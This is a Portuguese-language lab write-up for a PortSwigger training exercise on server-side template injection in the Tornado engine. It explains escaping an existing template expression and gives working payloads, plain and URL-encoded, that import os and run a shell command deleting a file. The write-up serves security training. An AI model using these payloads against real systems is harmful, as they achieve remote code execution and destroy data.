# Lab 02 — Basic server-side template injection (code context)

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context
**Categoria:** SSTI

## Objetivo
Identificar SSTI em contexto de código (dentro de uma expressão de template existente) no engine Tornado (Python) e executar RCE para deletar `/home/carlos/morale.txt`.

## Vulnerabilidade
O parâmetro `blog-post-author-display` controla como o nome do autor é exibido, e seu valor é inserido dentro de uma expressão `{{...}}` já existente no template. O atacante precisa sair do contexto atual antes de injetar código novo.

## Passos para resolver
1. Alterar o parâmetro `blog-post-author-display` para sair do contexto `{{...}}` atual.
2. Confirmar SSTI com expressão matemática.
3. Identificar o engine como Tornado pela sintaxe `{%...%}`.
4. Executar o payload final para deletar o arquivo.

## Payload

**Passo 1 — Sair do contexto atual e confirmar SSTI:**
```
blog-post-author-display=user.name}}{{7*7
```
Se a página mostrar `49`, há injeção.

**Payload final:**
```
blog-post-author-display=user.name}}{%25 import os %25}{{os.system('rm /home/carlos/morale.txt')
```

**Alternativa URL-encoded:**
```
blog-post-author-display=user.name%7D%7D%7B%25+import+os+%25%7D%7B%7Bos.system('rm+/home/carlos/morale.txt')
```

## Por que funciona
O template original tem algo como `{{blog-post-author-display}}`. Ao injetar `user.name}}{{7*7`, o template vira `{{user.name}}{{7*7}}` — fechando a expressão original e abrindo uma nova. O Tornado usa Python puro: `{% import os %}` importa o módulo `os`, e `{{ os.system('rm ...') }}` executa o comando. O `%25` é o encoding de `%` para evitar que o servidor interprete `%` como encoding de URL antes de chegar ao template.
